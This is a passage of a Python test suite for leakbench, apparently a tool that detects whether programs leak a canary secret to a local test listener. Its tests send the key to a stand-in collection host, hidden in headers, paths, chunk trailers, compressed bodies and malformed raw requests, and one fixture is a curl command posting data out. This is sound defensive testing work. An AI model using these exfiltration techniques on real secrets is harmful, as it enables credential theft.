        for name, broken, said in (
                ("the last copy of each request kept", lambda h: h[2:], "^1. the count is wrong"),
                ("the first copy dropped", lambda h: h[1:], "^1. the count is wrong"),
                ("a later /x in the first one's place", lambda h: h[3:] + h[1:], "^1. the time is wrong for copy 1 of /x[:,]"),
                ("a later /y in the first one's place", lambda h: h[:1] + h[2:3] + h[2:], "^1. the time is wrong for copy 1 of /y[:,]"),
                ("a later /x kept twice, where it came", lambda h: h[1:] + h[3:], "^1. the time is wrong for copy 1 of /x[:,]"),
                ("the later copy of both", lambda h: h[3:] + h[2:3] + h[2:], "^1. the time is wrong for copy 1 of /x[:,]")):
            with self.subTest(name), mock.patch.object(sandbox.Sink, "hits", lambda sink, b=broken: b(real(sink))):
                kept = self.in_mixed_order()
                with self.assertRaisesRegex(AssertionError, said):
                    self.check_mixed_order(*kept)

    def said_when(self, broken):
        """What the x, y, y, x check says with the listener broken this way."""
        real = sandbox.Sink.hits
        with mock.patch.object(sandbox.Sink, "hits", lambda sink: broken(real(sink))):
            kept = self.in_mixed_order()
        with self.assertRaises(AssertionError) as failed:
            self.check_mixed_order(*kept)
        said = str(failed.exception)
        return said, re.findall(r"copy (\d) of (/[xy]): sent (\S+) to (\S+) ms, (?:kept (\S+) ms|nothing kept)"
                                r"(  <-- (?:not this copy|missing))?", said)

    def test_a_wrong_copy_is_reported_with_both_times_side_by_side(self):
        # the later /x in the first one's place: both rows show the same kept time
        said, rows = self.said_when(lambda h: h[3:] + h[1:])
        self.assertTrue(said.startswith("1. the time is wrong for copy 1 of /x: not the one that came at that time "
                                        "(the count is right)\n"), said)
        self.assertNotIn("2. ", said)
        self.assertEqual([(r[0], r[1], bool(r[5])) for r in rows],
                         [("1", "/x", True), ("2", "/x", False), ("1", "/y", False), ("2", "/y", False)], said)
        self.assertEqual(rows[0][4], rows[1][4], said)
        self.assertGreater(float(rows[0][4]), float(rows[0][3]), said)

    def test_a_wrong_count_and_a_wrong_time_are_both_said_the_count_first(self):
        # from a public comment: the first /x dropped, so one copy is missing and the one left is the later one
        said, rows = self.said_when(lambda h: h[1:])
        self.assertRegex(said, r"\A1\. the count is wrong: .*\n2\. the time is wrong for copy 1 of /x: not the one that came at that time\n")
        self.assertNotIn("count is right", said)
        self.assertEqual([(r[4] != "", bool(r[5])) for r in rows], [(True, True), (False, True), (True, False), (True, False)], said)

    def test_a_wrong_count_alone_does_not_say_a_time_is_wrong(self):
        said, _rows = self.said_when(lambda h: h[:3])
        self.assertTrue(said.startswith("1. the count is wrong: "), said)
        self.assertNotIn("the time is wrong", said)
        self.assertNotIn("count is right", said)

    def test_a_copy_too_many_is_called_extra(self):
        said, _rows = self.said_when(lambda h: h + h[3:])
        self.assertTrue(said.startswith("1. the count is wrong: "), said)
        self.assertNotIn("the time is wrong", said)
        self.assertRegex(said, r"copy 3 of /x: not sent, kept \S+ ms  <-- extra\n")

    def test_two_copies_of_a_request_are_still_equal(self):
        # the time is not compared, or code that looks for repeats would never find one
        hits, _got, _spans = self.three_times()
        self.assertEqual(hits[0], hits[1])
        self.assertLess(hits[0].at, hits[1].at)

    def test_a_key_that_no_place_holds_is_a_leak_and_said(self):
        # the raw count finds the key and the places lose it (its only place dropped by `_parts`,
        # or missed by `where`): a leak with the error line, never n/a or masked
        c = self.sbx.canary
        real_parts, real_where = runner._parts, runner.where

        def drops_the_body(hit, find):
            return {**real_parts(hit, find), "body": ""}

        def misses_the_header(hits, find):
            channels, places = real_where(hits, find)
            return tuple(x for x in channels if x != "header"), [p for p in places if "header" not in p]
        for name, target, fault, sends in (("_parts drops the body", "_parts", drops_the_body, [{"body": c.encode()}]),
                                           ("where misses the header", "where", misses_the_header,
                                            [{"headers": [("X-Key", c)]}])):
            for output in ("done", "key=***"):
                with self.subTest(name, output=output), mock.patch.object(runner, target, fault):
                    got = self.run_with(sends, output=output)
                    self.assertEqual((got.status, got.route, got.channels, got.matches, got.raw_count),
                                     ("leaked", "sent", (), (), 1))
                    self.assertIn("in a part of the request not found (a bug)", got.detail)
                    self.assert_said(got, "INTERNAL ERROR: the key was counted 1 times in all, but 0 times by place "
                                          "(body 0, query 0, path 0, header 0)", "(1 in all, 0 by place)")

    def test_the_address_is_counted_as_the_places_count_it(self):
        # two copies found by different readings: with dots added (only the looser check sees it),
        # or `%` and the hex form (only as sent) next to the percent-encoded key (only decoded). In
        # the path and the query, or a header and the body, they count twice, by place and in all
        c = self.sbx.canary
        dotted = ".".join(c[i:i + 4] for i in range(0, len(c), 4))
        hexed, spelled = "%" + runner.disguises(c)["hex"], "".join(f"%{ord(x):02X}" for x in c)
        for name, sends, places in (
                ("dots, path and query", [{"path": f"/u/{dotted}?k={dotted}"}], {"query": 1, "path": 1}),
                ("% hex and percent-encoded, path and query", [{"path": f"/u/{hexed}?k={spelled}"}],
                 {"query": 1, "path": 1}),
                ("% hex and percent-encoded, header and body",
                 [{"headers": [("X-K", hexed)], "body": ("k=" + spelled).encode()}], {"body": 1, "header": 1})):
            with self.subTest(name):
                got = self.run_with(sends)
                self.assertEqual((got.status, dict(got.matches), got.raw_count), ("leaked", places, 2))
                self.assertEqual(report.match_line([got]), "Times the key was in a request: 2 = "
                                 + " + ".join(f"{p} 1" for p in runner.CHANNELS if p in places))

    def test_two_probes_that_are_off_the_other_way_are_each_said_with_their_numbers(self):
        # one probe's places miss a copy, another's count one twice: the totals agree (3 and 3),
        # the line still says it, and names each probe with both of its numbers
        c = self.sbx.canary
        real = runner._parts
        with mock.patch.object(runner, "_parts", lambda hit, find: {**real(hit, find), "body": ""}):
            short = self.run_with([{"headers": [("X-K", c)], "body": c.encode()}])
        with mock.patch.object(runner, "_parts", lambda hit, find: {**real(hit, find), "path": hit.address}):
            over = dataclasses.replace(self.run_with([{"path": "/x?k=" + c}]), probe_id="other-probe")
        line = report.match_line([short, over])
        self.assertTrue(line.startswith("INTERNAL ERROR: the key was counted 3 times in all, but 3 times by place"), line)
        self.assertIn(f"it differs for: {short.probe_id} (2 in all, 1 by place), other-probe (1 in all, 2 by place).",
                      line)
        self.assert_no_key(line)

    def assert_said(self, got, start, numbers):
        """The report and the JSON say that the places do not add up and name the probe, with its
        numbers; the results are still shown, the total is still the sum of the places, and the key
        is in none of it."""
        table, data = report.script_table([got], [], "x"), report.script_json([got], [])
        self.assertIn(start, table)
        self.assertIn(f"it differs for: {got.probe_id} {numbers}. This is a bug in leakbench", table)
        self.assertIn("canary arrived at the test listener", table.split("INTERNAL ERROR")[0])
        self.assertTrue(data["matches_line"].startswith(start), data["matches_line"])
        m = data["summary"]["matches"]
        self.assertEqual((m["total"], m["bad"]), (sum(m["by_place"].values()), [got.probe_id]))
        self.assertEqual([r["probe_id"] for r in data["results"]], [got.probe_id])
        self.assert_no_key(table, json.dumps(data))

    def assert_no_key(self, *texts):
        for text in texts:
            for form in (self.sbx.canary, *runner.disguises(self.sbx.canary).values()):
                self.assertNotIn(form, text)

    def test_a_header_is_named_only_from_a_fixed_list(self):
        # a header's name is the program's own text: it can be the key, or a disguise of it
        c = self.sbx.canary
        hexed = runner.disguises(c)["hex"]
        got = self.run_with([{"headers": [(c, "x")]},                            # the key as a header's name
                             {"headers": [("X-" + hexed, c)]},                    # a disguise in the name too
                             {"headers": [("authorization", "Bearer " + c)]},     # a known name, any spelling
                             {"headers": [("X-Key", c), ("User-Agent", "probe/1")]}])
        self.assertEqual((got.status, got.route, got.channels), ("leaked", "sent", ("header",)))
        self.assertIn("canary arrived at the test listener, in a header, the Authorization header", got.detail)
        self.assertEqual(dict(got.matches), {"header": 5})
        self.assertEqual(runner.header_part("x-api-key"), "the X-Api-Key header")
        self.assertEqual(runner.header_part(c), "a header")
        row = report.script_json([got], [])
        texts = [got.detail, json.dumps(row), report.script_table([got], [], "x"), repr(got)]
        for text in texts:
            for form in (c, *runner.disguises(c).values()):
                self.assertNotIn(form, text)
        placeholder = "sk_ph_openai_" + "Ab3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1x"     # a placeholder in a name: "a header"
        got = self.run_with([{"headers": [("X-" + placeholder, "1")]}])
        self.assertEqual(got.status, "n/a")
        self.assertIn("reached the listener, in a header; not the key", got.detail)
        self.assertNotIn(placeholder, got.detail)

    def test_only_a_placeholder_is_never_a_leak(self):
        placeholder = "sk_ph_openai_" + "Ab3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1x"
        got = self.run_with([{"headers": [("Authorization", "Bearer " + placeholder)]}])
        self.assertNotEqual(got.status, "leaked")
        self.assertEqual(got.status, "n/a")                                   # as before: nothing leaked here
        self.assertIn("only a stuntkey placeholder (sk_ph_...) reached the listener, in the Authorization "
                      "header; not the key", got.detail)
        self.assertEqual(got.channels, ())

    def test_nothing_reached_the_listener(self):
        got = self.run_with([])
        self.assertEqual((got.status, got.detail, got.reason), ("n/a", "nothing reached the listener",
                                                                "nothing_reached"))
        real = dataclasses.replace(self.probe, run={"kind": "sh", "cmd": "curl -d x https://api.openai.com/v1/x"})
        got = self.run_with([], real)
        self.assertEqual(got.status, "n/a")
        self.assertIn("nothing reached the listener (a program that ignores the proxy settings may have sent "
                      "it to the real host, api.openai.com)", got.detail)

    def test_a_request_without_the_key(self):
        got = self.run_with([{"body": b"hello"}])
        self.assertEqual((got.status, got.detail, got.reason),
                         ("n/a", "a request reached the listener, without the key", "sent_without_key"))

    def test_nothing_reached_is_never_a_pass_whatever_the_output(self):
        # masked output ("***") with nothing at the listener: the send was not seen, so not stopped
        def masked(_run, _box):
            return True, "token=***", ""
        for probe, host in ((self.probe, ""),
                            (dataclasses.replace(self.probe, run={"kind": "sh", "cmd": "curl -d x https://api.openai.com/v1"}),
                             "api.openai.com")):
            with mock.patch.object(runner, "_execute", masked):
                got = runner.run_probe(probe, self.sbx, profiles.get("none"), "none")
            self.assertEqual((got.status, got.reason), ("n/a", "nothing_reached"), probe.id)
            self.assertIn("nothing reached the listener", got.detail)
            self.assertIn("the key in the output was masked", got.detail)
            if host:
                self.assertIn("may have sent it to the real host, " + host, got.detail)
        # a request that came without the key is a send that was seen: masked output stays a pass
        def sent_without(_run, _box):
            self.send(body=b"hello")
            return True, "token=***", ""
        with mock.patch.object(runner, "_execute", sent_without):
            got = runner.run_probe(self.probe, self.sbx, profiles.get("none"), "none")
        self.assertEqual(got.status, "masked")
        self.assertIn("a request reached the listener, without the key", got.detail)


class TheTotals(unittest.TestCase):
    """The probe total as a sum that is checked, n/a split by why, and refusals by why."""

    def r(self, status, reason="", refused=()):
        return runner.Result("p", "c", "x", status, "detail", reason=reason, refused=refused)

    def test_the_sum_with_the_reasons(self):
        rows = ([self.r("blocked")] * 13 + [self.r("clean")] * 2 + [self.r("leaked")] * 3
                + [self.r("n/a", "tool_missing")])
        self.assertEqual(report.total_line(rows, report.SCRIPT_STATUSES),
                         "19 probes = 13 blocked + 2 clean + 3 leaked + 1 n/a (1 tool missing)")
        rows = [self.r("blocked")] * 61 + [self.r("masked")] * 3
        self.assertEqual(report.total_line(rows, report.STATUSES), "64 probes = 61 blocked + 3 masked")
        mixed = [self.r("n/a", "nothing_reached"), self.r("n/a", "nothing_reached"), self.r("n/a", "no_log")]
        self.assertEqual(report.total_line(mixed, report.SCRIPT_STATUSES),
                         "3 probes = 3 n/a (2 nothing reached the listener, 1 no log of its own)")
        self.assertEqual(report.na_reasons(mixed), {"nothing_reached": 2, "no_log": 1})

    def test_a_sum_that_does_not_add_up_is_said_and_the_results_are_still_shown(self):
        rows = [self.r("blocked"), runner.Result("odd-one", "c", "x", "weird", "a status no table counts")]
        line = report.total_line(rows, report.STATUSES)
        self.assertTrue(line.startswith("INTERNAL ERROR: the 2 probes and the outcomes counted"), line)
        table = report.to_table(rows, "x")
        self.assertIn(line, table)
        self.assertIn("odd-one", table)                              # the results are still printed
        self.assertIn("INTERNAL ERROR", json.loads(report.to_json(rows, "x"))["total_line"])

    def test_local_page_refusals_and_rejected_probes_on_their_own_lines(self):
        rows = [self.r("rejected", "", ("local_page", "local_page", "token")), self.r("blocked", refused=("host",))]
        table = report.script_table(rows, [], "x")
        self.assertIn("local-page requests refused: 2", table)
        self.assertIn("other requests refused: 2 (1 without this run's token, 1 for a host no probe names)", table)
        self.assertEqual(report.script_json(rows, [])["summary"]["refused"], {"local_page": 2, "token": 1, "host": 1})
        self.assertIn("REJECTED BY THE LISTENER (not a pass, 1): p", table)
        self.assertIn("2 probes = 1 blocked + 1 rejected", table)
        self.assertNotIn("NOT RUN HERE", table)
        self.assertEqual(report.script_json(rows, [])["rejected"], ["p"])
        self.assertEqual(report.script_json(rows, [])["summary"]["n/a_by_reason"], {})

    def test_every_n_a_has_a_reason(self):
        for rows in (TheScriptSet.none[0], TheScriptSet.hook[0], TheScriptSet.none[1]):
            for r in rows:
                if r.status == "n/a":
                    self.assertIn(r.reason, runner.NA_REASONS, r)
                else:
                    self.assertEqual(r.reason, "", r)


class NoCanaryInAnyOutput(unittest.TestCase):
    """The report, the JSON, the details and --scripts output name parts and counts, never the key."""

    def test_no_output_holds_the_canary(self):
        canary = sandbox.new_canary("prefixed")
        with mock.patch.object(sandbox, "new_canary", lambda style="prefixed": canary):
            core = harness.run("none")
            benign = harness.run_benign("none")
            scripts = harness.run_scripts("none")
        self.assertTrue(any(r.channels for r in scripts[0]))         # keys were sent, and their parts named
        texts = [report.to_table(core, "none", benign, scripts), report.to_json(core, "none", benign, scripts),
                 *(r.detail for r in core + benign + scripts[0] + scripts[1])]
        forms = [canary, *runner.disguises(canary).values()]
        for text in texts:
            for form in forms:
                self.assertNotIn(form, text)
class WhatARequestCarried(unittest.TestCase):
    """Which part of a request held the key, and a request that did not hold it."""

    def setUp(self):
        self.sbx = sandbox.with_sink(sandbox.build())
        self.addCleanup(sandbox.destroy, self.sbx)
        self.addCleanup(self.sbx.sink.close)
        self.probe = next(p for p in harness.load_scripts()[0] if p.check == "sent")

    def score(self, *requests, output=""):
        def send(_run, box):
            for method, url, headers, body in requests:
                conn = http.client.HTTPConnection("127.0.0.1", box.sink.port, timeout=5)
                user = box.sink.proxy_url.split("//")[1].split("@")[0]
                try:
                    conn.request(method, url, body, {"Proxy-Authorization": "Basic " + base64.b64encode(
                        user.encode()).decode(), "Host": "collect.leakbench.example", **headers})
                    conn.getresponse().read()
                finally:
                    conn.close()
            return True, output, ""
        with mock.patch.object(runner, "_execute", send):
            return runner.run_probe(self.probe, self.sbx, profiles.get("none"), "none")

    URL = "http://collect.leakbench.example"

    def test_each_place(self):
        key = self.sbx.canary
        spelled = "".join(f"%{ord(c):02x}" for c in key)
        for place, request in (
                ("body", ("POST", self.URL + "/x", {}, "k=" + key)),
                ("query", ("GET", self.URL + "/x?k=" + key, {}, None)),
                ("query", ("GET", self.URL + "/x?k=" + spelled, {}, None)),
                ("path", ("GET", self.URL + f"/x/{key}/y", {}, None)),
                ("header", ("GET", self.URL + "/x", {"Authorization": "Bearer " + key}, None)),
                ("header", ("GET", self.URL + "/x", {"X-Any": key}, None))):
            got = self.score(request)
            self.assertEqual((got.status, got.route, got.channels), ("leaked", "sent", (place,)), request)

    def test_two_places_in_two_requests(self):
        key = self.sbx.canary
        got = self.score(("GET", self.URL + "/x?k=" + key, {}, None), ("POST", self.URL + "/x", {}, key))
        self.assertEqual(got.channels, ("body", "query"))
        text = report.script_table([got], [], "none")
        self.assertIn("[sent: body, query]", text)
        self.assertIn("body 1, query 1, path 0, header 0", text)
        data = json.loads(json.dumps(report.script_json([got], [])))
        self.assertEqual(data["results"][0]["channels"], ["body", "query"])
        self.assertEqual(data["summary"]["sent_in"], {"body": 1, "query": 1, "path": 0, "header": 0})

    def test_a_request_without_the_key_is_not_a_leak(self):
        got = self.score(("POST", self.URL + "/x", {"Authorization": "Bearer another-token"}, "done"))
        self.assertEqual((got.status, got.route, got.channels), ("n/a", "", ()))
        self.assertIn("without the key", got.detail)

    def raw(self, *requests, output=""):
        """Requests written byte by byte: some programs send what http.client would not. A request
        can be a list of pieces, with a number of seconds to wait between them."""
        sink = self.sbx.sink
        token = base64.b64encode(sink.proxy_url.split("//")[1].split("@")[0].encode())

        def send(_run, _box):
            for request in requests:
                with socket.create_connection(("127.0.0.1", sink.port), timeout=5) as s:
                    try:
                        for piece in request if isinstance(request, list) else [request]:
                            if isinstance(piece, float):
                                time.sleep(piece)
                                continue
                            s.sendall(piece.replace(b"AUTH", b"Host: collect.leakbench.example\r\n"
                                                    b"Proxy-Authorization: Basic " + token))
                        s.shutdown(socket.SHUT_WR)
                        while s.recv(4096):
                            pass
                    except OSError:              # the listener may close first: a reset, or not connected
                        pass
            return True, output, ""
        with mock.patch.object(runner, "_execute", send):
            return runner.run_probe(self.probe, self.sbx, profiles.get("none"), "none")

    def test_odd_requests(self):
        key, url = self.sbx.canary.encode(), self.URL.encode() + b"/x"
        packed = zlib.compress(key)
        half = len(key) // 2
        for place, request in (
                ("path", b"GET " + url + b"#" + key + b" HTTP/1.1\r\nAUTH\r\n\r\n"),
                ("path", b"GET http://" + key + b"@collect.leakbench.example/ HTTP/1.1\r\nAUTH\r\n\r\n"),
                ("path", b"GET " + url + key[:half] + b"?" + key[half:] + b" HTTP/1.1\r\nAUTH\r\n\r\n"),
                ("path", key + b" " + url + b" HTTP/1.1\r\nAUTH\r\n\r\n"),
                ("header", b"GET " + url + b" HTTP/1.1\r\nAUTH\r\nX Key: " + key + b"\r\n\r\n"),
                ("header", b"GET " + url + b" HTTP/1.1\r\nAUTH\r\n" + key + b": 1\r\n\r\n"),
                ("header", b"GET " + url + b" HTTP/1.1\r\nAUTH\r\nProxy-Authorization: " + key + b"\r\n\r\n"),
                ("body", b"PROPFIND " + url + b" HTTP/1.1\r\nAUTH\r\nContent-Length: %d\r\n\r\n" % len(key) + key),
                ("body", b"POST " + url + b" HTTP/1.1\r\nAUTH\r\nBad Name: 1\r\nContent-Length: %d\r\n\r\n"
                 % len(key) + key),
                ("body", b"POST " + url + b" HTTP/1.1\r\nAUTH\r\nContent-Encoding: Deflate\r\nContent-Length: %d"
                 b"\r\n\r\n" % len(packed) + packed),
                ("header", b"POST " + url + b" HTTP/1.1\r\nAUTH\r\nTransfer-Encoding: chunked\r\n\r\n"
                 b"2\r\nab\r\n0\r\nX-Late: " + key + b"\r\n\r\n")):
            got = self.raw(request, output="***")
            self.assertEqual((got.status, got.channels), ("leaked", (place,)), request)

    def test_a_key_in_a_chunk_extension_or_a_trailer_is_counted(self):
        # what follows a `;` on a chunk's size line goes with the body, the lines after the last
        # chunk with the headers: counted by place and in the raw count, and leaked, not masked
        key, url = self.sbx.canary.encode(), self.URL.encode() + b"/x"
        head = b"POST " + url + b" HTTP/1.1\r\nAUTH\r\nTransfer-Encoding: chunked\r\n\r\n"
        for name, place, chunks in (
                ("on a chunk", "body", b"4;k=" + key + b"\r\ndone\r\n0\r\n\r\n"),
                ("on the last chunk", "body", b"4\r\ndone\r\n0;k=" + key + b"\r\n\r\n"),
                ("past 100 bytes", "body", b"4;pad=" + b"p" * 200 + b";k=" + key + b"\r\ndone\r\n0\r\n\r\n"),
                ("a trailer", "header", b"4\r\ndone\r\n0\r\nX-Late: " + key + b"\r\n\r\n")):
            with self.subTest(name):
                got = self.raw(head + chunks, output="***")
                self.assertEqual((got.status, got.route, got.channels), ("leaked", "sent", (place,)))
                self.assertEqual((dict(got.matches), got.raw_count), ({place: 1}, 1))
                self.assertEqual(report.match_line([got]), f"Times the key was in a request: 1 = {place} 1")
        # a size line, or extensions, too long to keep: not read whole, so never a pass
        for name, chunks in (("one line", b"4;k=" + b"x" * (1 << 16) + b"\r\ndone\r\n0\r\n\r\n"),
                             ("all of them", b"1;k=" + b"x" * 40000 + b"\r\na\r\n" + b"1;k=" + b"x" * 40000
                              + b"\r\nb\r\n0\r\n\r\n")):
            with self.subTest(name):
                got = self.raw(head + chunks, output="***")
                self.assertEqual((got.status, got.reason), ("n/a", "not_read_whole"))

    CHUNKED = b"POST http://collect.leakbench.example/x HTTP/1.1\r\nAUTH\r\nTransfer-Encoding: chunked\r\n\r\n"

    def test_a_chunked_body_is_read_strictly(self):
        # a size line is 1 to 16 hex digits, spaces or tabs, and `;` extensions; a chunk's data ends
        # with exactly CRLF or LF. A size line or an ending that is not one is kept with the body (a
        # key whole in it is found), and the request is not read whole: never a pass
        key = self.sbx.canary.encode()
        hexed = runner.disguises(self.sbx.canary)["hex"].encode()
        endings = b"".join(b"1\r\n" + b"xyzw"[i:i + 1] + key[8 * i:8 * i + 8] + b"\r\n" for i in range(4))
        for name, chunks, outcome in (
                ("a sign, and the key's hex form", b"-" + hexed + b"\r\n\r\n", ("leaked", "")),
                ("the same after a chunk", b"4\r\ndone\r\n-" + hexed + b"\r\n\r\n", ("leaked", "")),
                ("a whole key in a chunk's ending", b"4\r\ndone" + key + b"\r\n0\r\n\r\n", ("leaked", "")),
                ("the key over the endings of chunks", endings + b"0\r\n\r\n", ("n/a", "not_read_whole")),
                ("0x", b"0x4\r\ndone\r\n0\r\n\r\n", ("n/a", "not_read_whole")),
                ("_", b"4\r\ndone\r\n0_0\r\n\r\n", ("n/a", "not_read_whole")),
                ("17 digits", b"0" * 16 + b"4\r\ndone\r\n0\r\n\r\n", ("n/a", "not_read_whole")),
                ("no end of line after the last chunk", b"4\r\ndone\r\n0", ("n/a", "not_read_whole"))):
            with self.subTest(name):
                got = self.raw(self.CHUNKED + chunks, output="***")
                self.assertEqual((got.status, got.reason), outcome)
        for name, chunks in (("upper case", b"A\r\n0123456789\r\n0\r\n\r\n"),       # what is right still reads whole
                             ("spaces and an extension", b"4 \t;a=1\r\ndone\r\n0\r\n\r\n"),
                             ("LF alone", b"4\ndone\n0\n\n")):
            with self.subTest(name):
                self.assertEqual(self.raw(self.CHUNKED + chunks, output="***").status, "masked")

    def test_trailers_end_only_on_an_empty_line(self):
        # a line of spaces is not the end: what comes after it, even later, is read. 64 KB of
        # trailers, or a line with no end, is not read whole
        key = self.sbx.canary.encode()
        head = self.CHUNKED + b"4\r\ndone\r\n0\r\n"
        with self.subTest("a line of spaces, the key later"):
            got = self.raw([head + b"X-A: 1\r\n \r\n", 0.3, b"X-Late: " + key + b"\r\n\r\n"], output="***")
            self.assertEqual((got.status, got.channels, dict(got.matches), got.raw_count),
                             ("leaked", ("header",), {"header": 1}, 1))
        exact = b"".join(b"X-Pad-%05d: " % i + b"p" * 49 + b"\r\n" for i in range(1024))
        self.assertEqual(len(exact), 1 << 16)
        for name, request in (("exactly 64 KB, the key later", [head + exact, 0.3, b"X-Late: " + key + b"\r\n\r\n"]),
                              ("a line with no end", head + b"X-A: 1")):
            with self.subTest(name):
                got = self.raw(request, output="***")
                self.assertEqual((got.status, got.reason), ("n/a", "not_read_whole"))

    def test_codings_that_cannot_be_undone_are_not_a_pass(self):
        # transfer codings before chunked are undone as content codings are (gzip, zlib, deflate),
        # every line of Content-Encoding counts, and a coding that cannot be undone, or a body
        # whose end cannot be known, is not read whole
        key, head = self.sbx.canary.encode(), b"POST " + self.URL.encode() + b"/x HTTP/1.1\r\nAUTH\r\n"

        def chunked(data):
            return b"%x\r\n" % len(data) + data + b"\r\n0\r\n\r\n"
        packed, plain = zlib.compress(b"k=" + key), gzip.compress(b"done")
        for name, request, outcome in (
                # well packed and the key nowhere: only the framing can make these n/a
                ("gzip, not chunked", head + b"Transfer-Encoding: gzip\r\nContent-Length: %d\r\n\r\n" % len(plain)
                 + plain, "n/a"),
                ("chunked twice", head + b"Transfer-Encoding: chunked, chunked\r\n\r\n" + chunked(plain), "n/a"),
                ("deflate, chunked", head + b"Transfer-Encoding: deflate, chunked\r\n\r\n" + chunked(packed), "leaked"),
                ("gzip, chunked", head + b"Transfer-Encoding: gzip, chunked\r\n\r\n" + chunked(gzip.compress(key)),
                 "leaked"),
                ("identity, then deflate", head + b"Content-Encoding: identity\r\nContent-Encoding: deflate\r\n"
                 b"Content-Length: %d\r\n\r\n" % len(packed) + packed, "leaked"),
                ("br, chunked", head + b"Transfer-Encoding: br, chunked\r\n\r\n" + chunked(b"\x0b\x02\x80done\x03"), "n/a"),
                ("chunked first", head + b"Transfer-Encoding: chunked, gzip\r\n\r\n" + chunked(b"done"), "n/a"),
                ("not chunked", head + b"Transfer-Encoding: gzip\r\nContent-Length: 4\r\n\r\ndone", "n/a")):
            with self.subTest(name):
                got = self.raw(request, output="***")
                self.assertEqual(got.status, outcome)
                if outcome == "leaked":
                    self.assertEqual((got.channels, got.raw_count), (("body",), 1))
                else:
                    self.assertEqual(got.reason, "not_read_whole")

    def test_a_fragment_stays_after_the_query(self):
        # the part after a `#` stays where it was sent, after the query: a key never whole in the
        # address is not taken for sent, and a key after a `#` that follows a query is in the query
        key, url = self.sbx.canary.encode(), self.URL.encode() + b"/"
        with self.subTest("never whole"):
            got = self.raw(b"GET " + url + key[:9] + b"?q#" + key[9:] + b" HTTP/1.1\r\nAUTH\r\n\r\n", output="***")
            self.assertEqual((got.status, got.channels, got.raw_count), ("masked", (), 0))
        with self.subTest("after a query"):
            got = self.raw(b"GET " + url + b"x?q=1#" + key + b" HTTP/1.1\r\nAUTH\r\n\r\n", output="***")
            self.assertEqual((got.status, got.channels, dict(got.matches), got.raw_count),
                             ("leaked", ("query",), {"query": 1}, 1))

    def test_a_request_not_read_whole_is_counted_once(self):
        # a size line too long to keep, and more behind it: one request, one "cut"
        got = self.raw(self.CHUNKED + b"4;p=" + b"p" * (1 << 16) + b"\r\ndone\r\n0\r\n\r\n", output="***")
        self.assertEqual((got.status, got.reason, got.unread), ("n/a", "not_read_whole", ("cut",)))

    def test_packed_bodies(self):
        key = self.sbx.canary.encode()
        bare = zlib.compressobj(9, zlib.DEFLATED, -15)
        for body, encoding in ((gzip.compress(key), ""), (gzip.compress(key), "GZIP"),
                               (gzip.compress(b"first") + gzip.compress(key), "gzip"),
                               (bare.compress(key) + bare.flush(), "deflate")):
            self.assertIn(key, sandbox._unpacked(body, encoding)[0], encoding)
        self.assertEqual(sandbox._unpacked(b"plain", ""), (b"", True))
        self.assertFalse(sandbox._unpacked(b"whatever", "br")[1])
        self.assertFalse(sandbox._unpacked(gzip.compress(key), "gzip, br")[1])
        self.assertFalse(sandbox._unpacked(gzip.compress(b"") * 1000, "gzip")[1])     # not without end
        with mock.patch.object(sandbox, "MAX_BODY", 10):
            out, readable = sandbox._unpacked(gzip.compress(b"a" * 1000), "gzip")
            self.assertEqual((len(out), readable), (40, False))
        self.assertFalse(sandbox._unpacked(gzip.compress(key)[:-9], "gzip")[1])

    def test_what_was_not_read_whole_is_not_a_pass(self):
        url = self.URL.encode() + b"/x"
        head = b"POST " + url + b" HTTP/1.1\r\nAUTH\r\n"
        fine = head + b"Content-Length: 4\r\n\r\ndone"
        for request in (head + b"Content-Encoding: br\r\nContent-Length: 4\r\n\r\nabcd",
                        head + b"Content-Length: many\r\n\r\nabcd",
                        head + b"Transfer-Encoding: chunked\r\n\r\nzz\r\n",
                        head + b"Content-Length: 500\r\n\r\nabc",
                        head + b"Transfer-Encoding: chunked\r\n\r\n9\r\nabc",
                        head + b"\r\nno length was given",
                        fine + b"GET " + url + b"2 HTTP/1.1\r\n\r\n",
                        b"POST " + url + b"/no-token HTTP/1.1\r\nHost: collect.leakbench.example\r\n\r\n",
                        b"POST " + url + b" HTTP/9.9\r\nAUTH\r\n\r\n",
                        b"GET http://elsewhere.invalid/ HTTP/1.1\r\nAUTH\r\n\r\n"):
            got = self.raw(request, fine, output="***")          # "***" alone would read as masked
            self.assertIn((got.status, got.reason, got.detail.split(":")[0]),
                          {("n/a", "not_read_whole", "the listener could not read all of a request"),
                           ("rejected", "", "the listener refused a request")}, request)
        with mock.patch.object(sandbox, "MAX_BODY", 3):
            self.assertEqual(self.raw(fine, output="***").status, "n/a")
            chunked = head + b"Transfer-Encoding: chunked\r\n\r\n4\r\ndone\r\n0\r\n\r\n"
            self.assertEqual(self.raw(chunked, output="***").status, "n/a")
        with mock.patch.object(sandbox, "_unpacked", side_effect=ValueError):       # a fault of ours
            self.assertEqual(self.raw(fine, output="***").status, "n/a")
        self.assertEqual(self.raw(fine, output="***").status, "masked")
        # asked for the token and sent again with it: nothing is missing
        asked = b"POST " + url + b" HTTP/1.1\r\nHost: collect.leakbench.example\r\n\r\n"
        self.assertEqual(self.raw(asked, fine, output="***").status, "masked")

    def test_a_program_that_does_not_wait_for_the_answer(self):
        body = b"x" * (3 << 20) + self.sbx.canary.encode()
        sink = self.sbx.sink
        token = base64.b64encode(sink.proxy_url.split("//")[1].split("@")[0].encode())

        def send(_run, _box):
            with socket.create_connection(("127.0.0.1", sink.port), timeout=5) as s:
                s.sendall(b"POST " + self.URL.encode() + b"/x HTTP/1.1\r\nHost: collect.leakbench.example\r\n"
                          b"Proxy-Authorization: Basic " + token + b"\r\nContent-Length: %d\r\n\r\n" % len(body) + body)
            return True, "***", ""
        with mock.patch.object(runner, "_execute", send):
            for _ in range(5):
                got = runner.run_probe(self.probe, self.sbx, profiles.get("none"), "none")
                self.assertEqual((got.status, got.channels), ("leaked", ("body",)))

    def test_a_request_that_never_ends_is_not_a_pass(self):
        with socket.create_connection(("127.0.0.1", self.sbx.sink.port), timeout=5) as s:
            s.sendall(b"POST ")
            self.sbx.sink.settle(0.2)
            self.assertTrue(self.sbx.sink.lost())

    def test_each_sending_probe_has_its_own_listener(self):
        ports = []

        def note(probe, sbx, *_a):
            if probe.check == "sent":
                ports.append(sbx.sink.proxy_url)
            return runner.Result(probe.id, "c", "none", "n/a", "")
        with mock.patch.object(harness, "run_probe", note):
            harness.run_scripts("none")
        self.assertGreater(len(ports), 5)
        self.assertEqual(len(set(ports)), len(ports))

    def test_the_runs_own_token_is_not_part_of_a_request(self):
        token = self.sbx.sink.proxy_url.split(":")[2].split("@")[0]
